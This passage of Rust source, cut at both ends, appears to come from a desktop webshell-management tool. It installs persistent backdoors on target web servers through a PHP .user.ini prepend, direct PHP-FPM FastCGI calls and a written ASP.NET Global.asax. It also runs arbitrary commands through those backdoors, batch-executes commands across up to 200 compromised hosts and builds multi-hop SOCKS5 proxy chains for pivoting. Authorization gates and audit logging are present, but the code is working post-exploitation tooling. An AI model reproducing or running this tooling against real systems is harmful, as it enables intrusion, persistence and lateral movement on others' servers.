                kind: crate::memshell::KIND_ASPNET_GLOBAL.to_string(),
                runtime: "aspx".to_string(),
                feasible: aspx_verdict.is_ok(),
                reason: aspx_verdict.err(),
            },
        ])
    })
    .await
}

/// 注入内存马。`kind = php_user_ini` 时用 install_dir/trigger_url；
/// `kind = php_fcgi` 时用 fpm_target/script_filename。
#[tauri::command]
#[allow(clippy::too_many_arguments)]
pub async fn memshell_install(
    session_id: String,
    kind: String,
    install_dir: Option<String>,
    trigger_url: Option<String>,
    fpm_target: Option<String>,
    script_filename: Option<String>,
    app: AppHandle,
) -> Result<MemoryShell, String> {
    memshell_install_with_caller(
        policy::Caller::Human,
        session_id,
        kind,
        install_dir,
        trigger_url,
        fpm_target,
        script_filename,
        app,
    )
    .await
}

#[allow(clippy::too_many_arguments)]
pub async fn memshell_install_with_caller(
    caller: policy::Caller,
    session_id: String,
    kind: String,
    install_dir: Option<String>,
    trigger_url: Option<String>,
    fpm_target: Option<String>,
    script_filename: Option<String>,
    app: AppHandle,
) -> Result<MemoryShell, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        if !ctx.settings.http_enabled {
            return Err("真实网络协议未开启，禁止注入内存马".to_string());
        }
        policy::run(
            state,
            session_gate(
                "memshell.inject",
                caller,
                &ctx,
                serde_json::json!({
                    "kind": kind,
                    "install_dir": install_dir,
                    "trigger_url": trigger_url,
                    "fpm_target": fpm_target,
                    "script_filename": script_filename,
                }),
            ),
            || {
        let (session, info) = {
            let mut sessions = state
                .sessions
                .lock()
                .map_err(|_| "会话锁异常".to_string())?;
            let session = sessions.get_mut(&session_id)?;
            (session.state.clone(), session.info.clone())
        };
        let shell_id = ctx.shell.id.clone();
        let workspace_id = ctx.shell.workspace_id.clone();
        let instance_id = crate::memshell::instance_id_from_probe(&info, &shell_id);
        {
            let existing = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?
                .list_memory_shells(None, Some(&shell_id))
                .map_err(|error| error.to_string())?;
            if crate::memshell::has_orphan(&existing) {
                return Err("该目标存在无法卸载的内存马残留，请先人工清理后再注入".to_string());
            }
            if let Some(existing) = crate::memshell::find_idempotent(
                &existing,
                &kind,
                install_dir.as_deref(),
                fpm_target.as_deref(),
                script_filename.as_deref(),
            ) {
                // P6 幂等：同形态 + 同目标坐标已有活跃/待生效句柄 → 直接返回，
                // 不生成新 token、不重复写入（同一形态重复注入不叠加）。
                if let Ok(database) = state.database.lock() {
                    let _ = database.record_audit(
                        Some(&workspace_id),
                        Some(&shell_id),
                        "memshell.inject",
                        "success",
                        &format!("幂等复用已有句柄：{}（未重复注入）", existing.id),
                    );
                }
                return Ok(existing);
            }
        }

        let token = uuid::Uuid::new_v4().simple().to_string();
        let name = format!("m{}", &token[..8]);
        let now = chrono::Utc::now().to_rfc3339();

        let handle = if kind == crate::memshell::KIND_PHP_FCGI {
            let target_value = fpm_target
                .as_deref()
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .ok_or_else(|| "缺少 FPM 地址（例如 127.0.0.1:9000）".to_string())?;
            let script = script_filename
                .as_deref()
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .ok_or_else(|| "缺少 SCRIPT_FILENAME（目标上已存在的 PHP 文件）".to_string())?;
            let target = crate::memshell::fcgi::FcgiTarget::parse(target_value)?;
            let alive = crate::memshell::fcgi::check(&ctx.settings, &target, script, &token, &name);
            MemoryShell {
                id: uuid::Uuid::new_v4().to_string(),
                workspace_id: workspace_id.clone(),
                shell_id: Some(shell_id.clone()),
                runtime: "php".to_string(),
                kind: crate::memshell::KIND_PHP_FCGI.to_string(),
                name,
                token,
                // endpoint 字段存 FPM 地址，保证句柄自足
                endpoint: target.to_string_value(),
                install_path: script.to_string(),
                artifact: serde_json::json!({
                    "target": target.to_string_value(),
                    "script": script,
                })
                .to_string(),
                status: if alive { "active" } else { "pending" }.to_string(),
                installed_at: now.clone(),
                last_check_at: if alive { Some(now) } else { None },
                last_check_ok: alive,
                uninstall_attempts: 0,
                notes: if alive {
                    "FPM 直连，零落盘、无残留需清理".to_string()
                } else {
                    "FPM 未响应：请确认端口可达、SCRIPT_FILENAME 存在".to_string()
                },
            }
        } else if kind == crate::memshell::KIND_PHP_USER_INI {
            crate::memshell::php_user_ini_preconditions(&info)?;
            let dir = install_dir
                .as_deref()
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .ok_or_else(|| "缺少安装目录".to_string())?;
            let trigger = trigger_url
                .as_deref()
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .ok_or_else(|| "缺少触发 URL".to_string())?;
            let artifact = crate::memshell::php::install(
                ctx.protocol,
                session.as_ref(),
                &ctx.settings,
                dir,
                &name,
                &token,
            )
            .map_err(|error| format!("注入失败：{error}"))?;
            let alive =
                crate::memshell::check(&ctx.settings, trigger, &token, &name);
            MemoryShell {
                id: uuid::Uuid::new_v4().to_string(),
                workspace_id: workspace_id.clone(),
                shell_id: Some(shell_id.clone()),
                runtime: "php".to_string(),
                kind: crate::memshell::KIND_PHP_USER_INI.to_string(),
                name,
                token,
                endpoint: trigger.to_string(),
                install_path: artifact.payload_path.clone(),
                artifact: serde_json::to_string(&artifact).map_err(|error| error.to_string())?,
                status: if alive { "active" } else { "pending" }.to_string(),
                installed_at: now.clone(),
                last_check_at: if alive { Some(now) } else { None },
                last_check_ok: alive,
                uninstall_attempts: 0,
                notes: if alive {
                    String::new()
                } else {
                    "尚未生效：目标 PHP 会缓存 .user.ini（user_ini.cache_ttl，默认 300s），请稍后重试检测"
                        .to_string()
                },
            }
        } else if kind == crate::memshell::KIND_ASPNET_GLOBAL {
            crate::memshell::aspx::preconditions(&info)?;
            let dir = install_dir
                .as_deref()
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .ok_or_else(|| "缺少应用根目录".to_string())?;
            let trigger = trigger_url
                .as_deref()
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .ok_or_else(|| "缺少触发 URL（应用下任意可访问地址即可，Global.asax 每次请求都会执行）".to_string())?;
            let path = crate::memshell::aspx::asax_path(dir);
            // 覆盖应用自身的 Global.asax 会直接毁掉目标应用：先列举目录确认。
            // 列举失败也中止 —— 宁可装不上，也不猜。
            let listing = ctx
                .protocol
                .list_dir(session.as_ref(), dir, &ctx.settings)
                .map_err(|error| format!("无法确认目标是否已有 Global.asax，已中止：{error}"))?;
            if listing
                .entries
                .iter()
                .any(|entry| !entry.is_dir && entry.name.eq_ignore_ascii_case("Global.asax"))
            {
                return Err(
                    "目标应用已存在 Global.asax（通常是应用自身入口），覆盖会破坏应用；已中止"
                        .to_string(),
                );
            }
            let payload = crate::memshell::aspx::build_payload(&token, &name);
            crate::memshell::validate_payload_contract(
                crate::memshell::KIND_ASPNET_GLOBAL,
                &payload,
            )?;
            ctx.protocol
                .write_file(session.as_ref(), &path, payload.as_bytes(), &ctx.settings)
                .map_err(|error| format!("写入 Global.asax 失败：{error}"))?;
            let alive = crate::memshell::check(&ctx.settings, trigger, &token, &name);
            MemoryShell {
                id: uuid::Uuid::new_v4().to_string(),
                workspace_id: workspace_id.clone(),
                shell_id: Some(shell_id.clone()),
                runtime: "aspx".to_string(),
                kind: crate::memshell::KIND_ASPNET_GLOBAL.to_string(),
                name,
                token,
                endpoint: trigger.to_string(),
                install_path: path.clone(),
                artifact: serde_json::json!({ "path": path }).to_string(),
                status: if alive { "active" } else { "pending" }.to_string(),
                installed_at: now.clone(),
                last_check_at: if alive { Some(now) } else { None },
                last_check_ok: alive,
                uninstall_attempts: 0,
                notes: if alive {
                    "文件型持久化（非内存马）；**未经 IIS 实机验证**，请在测试环境确认".to_string()
                } else {
                    "尚未生效：首次请求会触发 ASP.NET 编译 Global.asax，可稍后重试检测".to_string()
                },
            }
        } else {
            return Err(format!("不支持的内存马形态：{kind}"));
        };

        {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            database
                .insert_memory_shell(&handle)
                .map_err(|error| error.to_string())?;
            database
                .set_memory_shell_instance(&handle.id, &instance_id)
                .map_err(|error| error.to_string())?;
            database
                .record_audit(
                    Some(&workspace_id),
                    Some(&shell_id),
                    "memshell.inject",
                    if handle.last_check_ok { "success" } else { "pending" },
                    &format!(
                        "形态：{}；目标：{}；位置：{}",
                        handle.kind, handle.endpoint, handle.install_path
                    ),
                )
                .map_err(|error| error.to_string())?;
        }
        Ok(handle)
            },
        )
    })
    .await
}

/// 存活检测。可反复调用（`pending` 状态会因 cache_ttl 过期而转为 active）。
#[tauri::command]
pub async fn memshell_check(handle_id: String, app: AppHandle) -> Result<bool, String> {
    blocking(app, move |state| {
        let (handle, settings) = {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            let handle = database
                .memory_shell(&handle_id)
                .map_err(|error| error.to_string())?
                .ok_or_else(|| format!("内存马句柄不存在：{handle_id}"))?;
            let settings = database.get_settings().map_err(|error| error.to_string())?;
            (handle, settings)
        };
        if !settings.http_enabled {
            return Err("真实网络协议未开启，无法检测".to_string());
        }
        let alive = if handle.kind == crate::memshell::KIND_PHP_FCGI {
            let target = crate::memshell::fcgi::FcgiTarget::parse(&handle.endpoint)?;
            crate::memshell::fcgi::check(
                &settings,
                &target,
                &handle.install_path,
                &handle.token,
                &handle.name,
            )
        } else {
            crate::memshell::check(&settings, &handle.endpoint, &handle.token, &handle.name)
        };
        let status = if alive {
            "active".to_string()
        } else if handle.status == "orphaned"
            || crate::memshell::is_terminal_lifecycle_status(&handle.status)
        {
            handle.status.clone()
        } else {
            "stale".to_string()
        };
        {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            database
                .update_memory_shell_check(&handle.id, &status, alive)
                .map_err(|error| error.to_string())?;
            database
                .record_audit(
                    Some(&handle.workspace_id),
                    handle.shell_id.as_deref(),
                    "memshell.check",
                    if alive { "success" } else { "failed" },
                    &format!("句柄：{}；状态：{status}", handle.id),
                )
                .map_err(|error| error.to_string())?;
        }
        Ok(alive)
    })
    .await
}

/// 中和内存马。
///
/// - `php_fcgi`：零落盘，无残留，直接标记为已卸载；
/// - `php_user_ini`：改写为无害占位 + 摘除 `.user.ini`。**不删除载荷文件** ——
///   目标 PHP 会缓存 `.user.ini` 的 prepend 路径，文件缺失会让站点在 TTL 内每个
///   请求 500（已实测）。
#[tauri::command]
pub async fn memshell_uninstall(handle_id: String, app: AppHandle) -> Result<String, String> {
    memshell_uninstall_with_caller(policy::Caller::Human, handle_id, app).await
}

/// 尝试用活跃会话把 PHP `.user.ini` 从句柄备份还原。
/// 返回 `Ok(true)` 表示已还原，`Ok(false)` 表示不适用或没有活跃会话。
fn restore_php_user_ini_backup(state: &AppState, handle: &MemoryShell) -> Result<bool, String> {
    if handle.kind != crate::memshell::KIND_PHP_USER_INI {
        return Ok(false);
    }
    let Some(shell_id) = handle.shell_id.as_deref() else {
        return Ok(false);
    };
    let artifact: crate::memshell::php::PhpArtifact =
        serde_json::from_str(&handle.artifact).map_err(|error| error.to_string())?;
    let Some(session_id) = ({
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        sessions.find_by_profile(shell_id)
    }) else {
        return Ok(false);
    };
    let ctx = session_ctx(state, &session_id)?;
    with_session(state, &session_id, |session| {
        crate::memshell::php::restore_ini_from_backup(
            ctx.protocol,
            session,
            &ctx.settings,
            &artifact,
        )
    })?;
    Ok(true)
}

pub async fn memshell_uninstall_with_caller(
    caller: policy::Caller,
    handle_id: String,
    app: AppHandle,
) -> Result<String, String> {
    blocking(app, move |state| {
        let (handle, settings) = {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            let handle = database
                .memory_shell(&handle_id)
                .map_err(|error| error.to_string())?
                .ok_or_else(|| format!("内存马句柄不存在：{handle_id}"))?;
            let settings = database.get_settings().map_err(|error| error.to_string())?;
            (handle, settings)
        };
        let gate = policy::GateRequest::new(
            "memshell.uninject",
            caller,
            serde_json::json!({ "handle_id": handle.id, "kind": handle.kind }),
        )
        .session(
            handle.shell_id.as_deref().unwrap_or(""),
            &handle.workspace_id,
            &handle.endpoint,
        );
        policy::run(state, gate, || {
            if handle.kind == crate::memshell::KIND_PHP_FCGI {
                {
                    let database = state
                        .database
                        .lock()
                        .map_err(|_| "数据库锁异常".to_string())?;
                    database
                        .update_memory_shell_lifecycle(
                            &handle.id,
                            crate::memshell::STATUS_VERIFIED_REMOVED,
                            "FPM 直连形态零落盘，无残留（无需目标探针）",
                            true,
                        )
                        .map_err(|error| error.to_string())?;
                    database
                        .record_audit(
                            Some(&handle.workspace_id),
                            handle.shell_id.as_deref(),
                            "memshell.uninstall",
                            "success",
                            &format!("句柄：{}；VERIFIED_REMOVED（FPM 直连无残留）", handle.id),
                        )
                        .map_err(|error| error.to_string())?;
                }
                return Ok(
                    "FPM 直连形态不落盘，已标记 VERIFIED_REMOVED（目标上无残留）".to_string(),
                );
            }

            let outcome =
                crate::memshell::uninstall_via_payload(&settings, &handle.endpoint, &handle.token);
            match outcome {
                Ok(()) => {
                    // 有活跃会话时优先用句柄备份完整还原 `.user.ini`（不只摘行）。
                    let restore_note = match restore_php_user_ini_backup(state, &handle) {
                        Ok(true) => "；已从句柄备份还原 .user.ini".to_string(),
                        Ok(false) => String::new(),
                        Err(error) => format!("；.user.ini 备份还原失败：{error}"),
                    };
                    // P6：卸载后必须用只读探针（ping）核验，不静默标绿。
                    let verify = crate::memshell::verify_absent(&settings, &handle);
                    let (status, verified, audit_outcome, message, success) = match verify {
                        crate::memshell::VerifyOutcome::Absent => {
                            let detail = if handle.kind == crate::memshell::KIND_ASPNET_GLOBAL {
                                "Global.asax 已自删，只读探针确认不再响应（VERIFIED_REMOVED）".to_string()
                            } else {
                                format!(
                                    "载荷已中和，只读探针确认不再响应（VERIFIED_REMOVED）；占位文件待 TTL 后清理{restore_note}"
                                )
                            };
                            (
                                crate::memshell::STATUS_VERIFIED_REMOVED,
                                true,
                                "success",
                                detail,
                                true,
                            )
                        }
                        crate::memshell::VerifyOutcome::StillActive => (
                            crate::memshell::STATUS_CLEANUP_FAILED_MANUAL_REQUIRED,
                            false,
                            "failed",
                            "卸载指令已发送，但只读探针仍检测到载荷存活（CLEANUP_FAILED_MANUAL_REQUIRED）"
                                .to_string(),
                            false,
                        ),
                        crate::memshell::VerifyOutcome::Unreachable(reason) => (
                            crate::memshell::STATUS_INSTANCE_TERMINATED_UNVERIFIED,
                            false,
                            "unverified",
                            format!(
                                "卸载指令已发送，但只读核验无法完成（INSTANCE_TERMINATED_UNVERIFIED）：{reason}"
                            ),
                            true,
                        ),
                    };
                    {
                        let database = state
                            .database
                            .lock()
                            .map_err(|_| "数据库锁异常".to_string())?;
                        database
                            .update_memory_shell_lifecycle(&handle.id, status, &message, verified)
                            .map_err(|error| error.to_string())?;
                        database
                            .record_audit(
                                Some(&handle.workspace_id),
                                handle.shell_id.as_deref(),
                                "memshell.uninstall",
                                audit_outcome,
                                &format!("句柄：{}；状态：{status}；{message}", handle.id),
                            )
                            .map_err(|error| error.to_string())?;
                    }
                    if success { Ok(message) } else { Err(message) }
                }
                Err(error) => {
                    // 兜底：载荷自毁失败时，用活跃会话从句柄备份还原 `.user.ini`，
                    // 并重新做只读核验；确认载荷已不再被 prepend 才标 VERIFIED_REMOVED。
                    if restore_php_user_ini_backup(state, &handle).unwrap_or(false)
                        && matches!(
                            crate::memshell::verify_absent(&settings, &handle),
                            crate::memshell::VerifyOutcome::Absent
                        )
                    {
                        let message = format!(
                            "载荷自毁失败（{error}），但已从句柄备份还原 .user.ini，只读探针确认不再响应（VERIFIED_REMOVED）"
                        );
                        {
                            let database = state
                                .database
                                .lock()
                                .map_err(|_| "数据库锁异常".to_string())?;
                            database
                                .update_memory_shell_lifecycle(
                                    &handle.id,
                                    crate::memshell::STATUS_VERIFIED_REMOVED,
                                    &message,
                                    true,
                                )
                                .map_err(|inner| inner.to_string())?;
                            database
                                .record_audit(
                                    Some(&handle.workspace_id),
                                    handle.shell_id.as_deref(),
                                    "memshell.uninstall",
                                    "success",
                                    &format!(
                                        "句柄：{}；状态：{}；{message}",
                                        handle.id,
                                        crate::memshell::STATUS_VERIFIED_REMOVED
                                    ),
                                )
                                .map_err(|inner| inner.to_string())?;
                        }
                        return Ok(message);
                    }
                    let status = crate::memshell::classify_cleanup_failure(&error);
                    let audit_outcome = if status
                        == crate::memshell::STATUS_INSTANCE_TERMINATED_UNVERIFIED
                    {
                        "unverified"
                    } else {
                        "failed"
                    };
                    {
                        let database = state
                            .database
                            .lock()
                            .map_err(|_| "数据库锁异常".to_string())?;
                        database
                            .mark_memory_shell_uninstall_failed(&handle.id, status, &error)
                            .map_err(|inner| inner.to_string())?;
                        database
                            .record_audit(
                                Some(&handle.workspace_id),
                                handle.shell_id.as_deref(),
                                "memshell.uninstall",
                                audit_outcome,
                                &format!("句柄：{}；状态：{status}；{error}", handle.id),
                            )
                            .map_err(|inner| inner.to_string())?;
                    }
                    Err(format!("卸载未完成（{status}）：{error}"))
                }
            }
        })
    })
    .await
}

/// 列出内存马句柄（可按 Workspace / Shell 过滤）。
#[tauri::command]
pub async fn memshell_list(
    workspace_id: Option<String>,
    shell_id: Option<String>,
    app: AppHandle,
) -> Result<Vec<MemoryShell>, String> {
    blocking(app, move |state| {
        state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .list_memory_shells(workspace_id.as_deref(), shell_id.as_deref())
            .map_err(|error| error.to_string())
    })
    .await
}

/// 按实例（Pod / 主机）维度列出内存马句柄（P6 多副本登记视图）。
#[tauri::command]
pub async fn memshell_instances(
    workspace_id: Option<String>,
    shell_id: Option<String>,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let database = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?;
        let handles = database
            .list_memory_shells(workspace_id.as_deref(), shell_id.as_deref())
            .map_err(|error| error.to_string())?;
        let mut out = Vec::new();
        for handle in handles {
            let instance_id = database
                .memory_shell_instance(&handle.id)
                .unwrap_or_default();
            out.push(serde_json::json!({
                "id": handle.id,
                "instanceId": instance_id,
                "kind": handle.kind,
                "name": handle.name,
                "status": handle.status,
                "endpoint": handle.endpoint,
                "installPath": handle.install_path,
                "installedAt": handle.installed_at,
            }));
        }
        Ok(serde_json::Value::Array(out))
    })
    .await
}

/// 经内存马执行命令（验证通道可用 / 临时取用）。
#[tauri::command]
pub async fn memshell_exec(
    handle_id: String,
    command: String,
    app: AppHandle,
) -> Result<String, String> {
    blocking(app, move |state| {
        let (handle, settings) = {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            let handle = database
                .memory_shell(&handle_id)
                .map_err(|error| error.to_string())?
                .ok_or_else(|| format!("内存马句柄不存在：{handle_id}"))?;
            let settings = database.get_settings().map_err(|error| error.to_string())?;
            (handle, settings)
        };
        if !settings.http_enabled {
            return Err("真实网络协议未开启".to_string());
        }
        let gate = policy::GateRequest::new(
            "memshell.exec",
            policy::Caller::Human,
            serde_json::json!({ "handle_id": handle.id, "command": command }),
        )
        .session(
            handle.shell_id.as_deref().unwrap_or(""),
            &handle.workspace_id,
            &handle.endpoint,
        );
        policy::run(state, gate, || {
            let output = if handle.kind == crate::memshell::KIND_PHP_FCGI {
                let target = crate::memshell::fcgi::FcgiTarget::parse(&handle.endpoint)?;
                crate::memshell::fcgi::exec(
                    &settings,
                    &target,
                    &handle.install_path,
                    &handle.token,
                    &handle.name,
                    &command,
                )?
            } else {
                crate::memshell::exec(&settings, &handle.endpoint, &handle.token, &command)?
            };
            state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?
                .record_audit(
                    Some(&handle.workspace_id),
                    handle.shell_id.as_deref(),
                    "memshell.exec",
                    "success",
                    &format!(
                        "句柄：{}；命令：{}",
                        handle.id,
                        truncate_chars(&command, 200)
                    ),
                )
                .map_err(|error| error.to_string())?;
            Ok(output)
        })
    })
    .await
}

// ---------------------------------------------------------------------------
// 批量与多目标编排
//
// 设计取向：编排放在后端，以保证会话生命周期可控（只断开自己建立的会话）、
// 并发受限、审计可汇总；每个目标的授权检查仍由 require_authorized_for 逐个完成。
// ---------------------------------------------------------------------------

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct OrchestrationSpec {
    pub shell_ids: Vec<String>,
    pub op: OrchestrationOp,
    #[serde(default = "default_orchestration_concurrency")]
    pub concurrency: u32,
    #[serde(default)]
    pub stop_on_error: bool,
    #[serde(default = "default_true")]
    pub auto_connect: bool,
    #[serde(default)]
    pub disconnect_after: bool,
}

#[derive(serde::Deserialize)]
#[serde(
    tag = "type",
    rename_all = "camelCase",
    rename_all_fields = "camelCase"
)]
pub enum OrchestrationOp {
    Command {
        command: String,
    },
    Plugin {
        plugin_id: String,
        #[serde(default)]
        params: serde_json::Value,
    },
    ListDir {
        path: String,
    },
}

fn default_orchestration_concurrency() -> u32 {
    4
}

fn default_true() -> bool {
    true
}

fn orchestration_op_label(op: &OrchestrationOp) -> String {
    match op {
        OrchestrationOp::Command { command } => format!("命令：{}", truncate_chars(command, 80)),
        OrchestrationOp::Plugin { plugin_id, .. } => format!("插件：{plugin_id}"),
        OrchestrationOp::ListDir { path } => format!("列目录：{path}"),
    }
}

fn execute_orchestration_op(
    state: &AppState,
    session_id: &str,
    shell: &ShellProfile,
    settings: &AppSettings,
    op: &OrchestrationOp,
) -> Result<String, String> {
    let (session_state, protocol_id) = {
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        let session = sessions.get_mut(session_id)?;
        (session.state.clone(), session.protocol_id.clone())
    };
    let protocol = state
        .protocols
        .get(&protocol_id)
        .ok_or_else(|| format!("未知协议：{protocol_id}"))?;
    match op {
        OrchestrationOp::Command { command } => {
            let gate = policy::GateRequest::new(
                "os.exec",
                policy::Caller::Playbook,
                serde_json::json!({ "command": command, "mode": "orchestrate" }),
            )
            .session(&shell.id, &shell.workspace_id, &shell.endpoint);
            policy::run(state, gate, || {
                protocol
                    .execute_command(session_state.as_ref(), command, settings)
                    .map(|output| output.stdout)
                    .map_err(|error| error.to_string())
            })
        }
        OrchestrationOp::ListDir { path } => protocol
            .list_dir(session_state.as_ref(), path, settings)
            .map(|listing| serde_json::to_string(&listing).unwrap_or_default())
            .map_err(|error| error.to_string()),
        OrchestrationOp::Plugin { plugin_id, params } => {
            let gate = policy::GateRequest::new(
                "plugin.run",
                policy::Caller::Playbook,
                serde_json::json!({ "plugin_id": plugin_id, "params": params }),
            )
            .session(&shell.id, &shell.workspace_id, &shell.endpoint);
            policy::run(state, gate, || {
                let plugin = {
                    let registry = state
                        .feature_plugins
                        .lock()
                        .map_err(|_| "插件注册表锁异常".to_string())?;
                    registry
                        .get(plugin_id)
                        .ok_or_else(|| format!("未知功能插件：{plugin_id}"))?
                        .clone()
                };
                let runtime = if shell.runtime.is_empty() {
                    "php"
                } else {
                    shell.runtime.as_str()
                };
                plugin
                    .execute(protocol, session_state.as_ref(), runtime, params, settings)
                    .map(|value| value.to_string())
                    .map_err(|error| error.to_string())
            })
        }
    }
}

fn run_orchestration_target(
    state: &AppState,
    shell_id: &str,
    spec: &OrchestrationSpec,
) -> serde_json::Value {
    let started = std::time::Instant::now();
    let mut created_session = false;
    let mut session_id_opt: Option<String> = None;

    let result = (|| -> Result<(String, String), String> {
        let (shell, settings) = load_shell_and_settings(state, shell_id)?;
        require_authorized_for(state, &shell, &settings)?;
        let existing = {
            let sessions = state
                .sessions
                .lock()
                .map_err(|_| "会话锁异常".to_string())?;
            sessions.session_id_for_profile(&shell.id)
        };
        let session_id = match existing {
            Some(id) => id,
            None => {
                if !spec.auto_connect {
                    return Err("目标未连接，且未开启自动连接".to_string());
                }
                let (_result, id) = connect_shell_impl(state, &shell.id)?;
                created_session = true;
                id
            }
        };
        session_id_opt = Some(session_id.clone());
        let output = execute_orchestration_op(state, &session_id, &shell, &settings, &spec.op)?;
        Ok((shell.name.clone(), output))
    })();

    // 只断开本次任务自己建立的会话，绝不碰用户手动建立的会话
    if created_session
        && spec.disconnect_after
        && let Some(session_id) = &session_id_opt
        && let Ok(mut sessions) = state.sessions.lock()
    {
        sessions.remove(session_id);
    }

    let elapsed_ms = started.elapsed().as_millis() as u64;
    match result {
        Ok((name, output)) => serde_json::json!({
            "shellId": shell_id,
            "shellName": name,
            "ok": true,
            "elapsedMs": elapsed_ms,
            "output": truncate_chars(&output, 4000),
            "error": "",
        }),
        Err(error) => serde_json::json!({
            "shellId": shell_id,
            "shellName": shell_id,
            "ok": false,
            "elapsedMs": elapsed_ms,
            "output": "",
            "error": error,
        }),
    }
}

fn orchestrate_run_impl(
    state: &AppState,
    spec: OrchestrationSpec,
) -> Result<serde_json::Value, String> {
    if spec.shell_ids.is_empty() {
        return Err("请至少选择一个目标 Shell".to_string());
    }
    if spec.shell_ids.len() > 200 {
        return Err("单次最多 200 个目标".to_string());
    }
    let workers = (spec.concurrency as usize)
        .clamp(1, 8)
        .min(spec.shell_ids.len());
    let stop = std::sync::atomic::AtomicBool::new(false);

    let outcomes: Vec<serde_json::Value> = std::thread::scope(|scope| {
        let mut handles = Vec::new();
        for worker in 0..workers {
            let ids = &spec.shell_ids;
            let spec_ref = &spec;
            let stop_ref = &stop;
            handles.push(scope.spawn(move || {
                let mut local = Vec::new();
                let mut index = worker;
                while index < ids.len() {
                    if stop_ref.load(std::sync::atomic::Ordering::Relaxed) {
                        break;
                    }
                    let outcome = run_orchestration_target(state, &ids[index], spec_ref);
                    if spec_ref.stop_on_error && outcome["ok"] == false {
                        stop_ref.store(true, std::sync::atomic::Ordering::Relaxed);
                    }
                    local.push(outcome);
                    index += workers;
                }
                local
            }));
        }
        let mut all = Vec::new();
        for handle in handles {
            if let Ok(items) = handle.join() {
                all.extend(items);
            }
        }
        all
    });

    // 按输入顺序输出，便于前端对齐
    let mut ordered = Vec::with_capacity(spec.shell_ids.len());
    for id in &spec.shell_ids {
        if let Some(item) = outcomes.iter().find(|item| item["shellId"] == *id) {
            ordered.push(item.clone());
        }
    }
    let ok = ordered.iter().filter(|item| item["ok"] == true).count();
    let failed = ordered.len() - ok;

    if let Ok(database) = state.database.lock() {
        let _ = database.record_audit(
            None,
            None,
            "orchestrate.run",
            if failed == 0 { "success" } else { "partial" },
            &format!(
                "{}；目标 {}，成功 {ok}，失败 {failed}",
                orchestration_op_label(&spec.op),
                spec.shell_ids.len()
            ),
        );
        // 只为失败目标写明细，避免 N 个成功目标淹没审计表
        for item in &ordered {
            if item["ok"] == false {
                let _ = database.record_audit(
                    None,
                    None,
                    "orchestrate.target",
                    "failed",
                    &format!(
                        "目标 {}：{}",
                        item["shellId"].as_str().unwrap_or(""),
                        item["error"].as_str().unwrap_or("")
                    ),
                );
            }
        }
    }

    Ok(serde_json::json!({
        "total": ordered.len(),
        "ok": ok,
        "failed": failed,
        "outcomes": ordered,
    }))
}

/// 批量执行：命令 / 功能插件 / 列目录（多目标）。
#[tauri::command]
pub async fn orchestrate_run(
    spec: OrchestrationSpec,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| orchestrate_run_impl(state, spec)).await
}

// ---------------------------------------------------------------------------
// 多跳代理链
// ---------------------------------------------------------------------------

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProxyHopSpec {
    /// 该跳对应的 Shell（用于逐个做授权复查与审计）。
    pub shell_id: String,
    /// 从前一跳看该 SOCKS5 的地址（第一跳是从操作机看）。
    pub host: String,
    pub port: u16,
    pub username: Option<String>,
    pub password: Option<String>,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProxyChainSpec {
    pub hops: Vec<ProxyHopSpec>,
    /// 本地监听端口，0 = 随机。
    #[serde(default)]
    pub local_port: u16,
    /// 固定转发目标；留空则为动态 SOCKS5（客户端自行指定目标）。
    pub target_host: Option<String>,
    pub target_port: Option<u16>,
}

/// 启动多跳代理链，返回本地 SOCKS5 地址。
#[tauri::command]
pub async fn proxy_chain_start(
    spec: ProxyChainSpec,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    proxy_chain_start_with_caller(policy::Caller::Human, spec, app).await
}

pub async fn proxy_chain_start_with_caller(
    caller: policy::Caller,
    spec: ProxyChainSpec,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        if spec.hops.is_empty() {
            return Err("请至少配置一跳".to_string());
        }
        if spec.hops.len() > 8 {
            return Err("代理链最多 8 跳".to_string());
        }
        let settings = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .get_settings()
            .map_err(|error| error.to_string())?;
        if !settings.http_enabled {
            return Err("真实网络协议未开启".to_string());
        }

        // 每一跳都必须通过授权复查（与其它目标操作同一把尺子）
        let mut hops = Vec::with_capacity(spec.hops.len());
        for hop in &spec.hops {
            let (shell, settings) = load_shell_and_settings(state, &hop.shell_id)?;
            require_authorized_for(state, &shell, &settings)?;
            hops.push(crate::proxy_chain::ChainHop {
                host: hop.host.clone(),
                port: hop.port,
                auth: match (&hop.username, &hop.password) {
                    (Some(user), Some(pass)) if !user.is_empty() => {
                        Some((user.clone(), pass.clone()))
                    }
                    _ => None,
                },
            });
        }

        let fixed = match (&spec.target_host, spec.target_port) {
            (Some(host), Some(port)) if !host.trim().is_empty() => {
                Some((host.trim().to_string(), port))
            }
            _ => None,
        };
        let timeout = std::time::Duration::from_secs(settings.default_timeout_secs.clamp(1, 300));
        let target_host = spec
            .target_host
            .as_deref()
            .map(str::trim)
            .filter(|value| !value.is_empty())
            .unwrap_or("dynamic-socks");
        policy::run(
            state,
            policy::GateRequest::new(
                "tunnel.open",
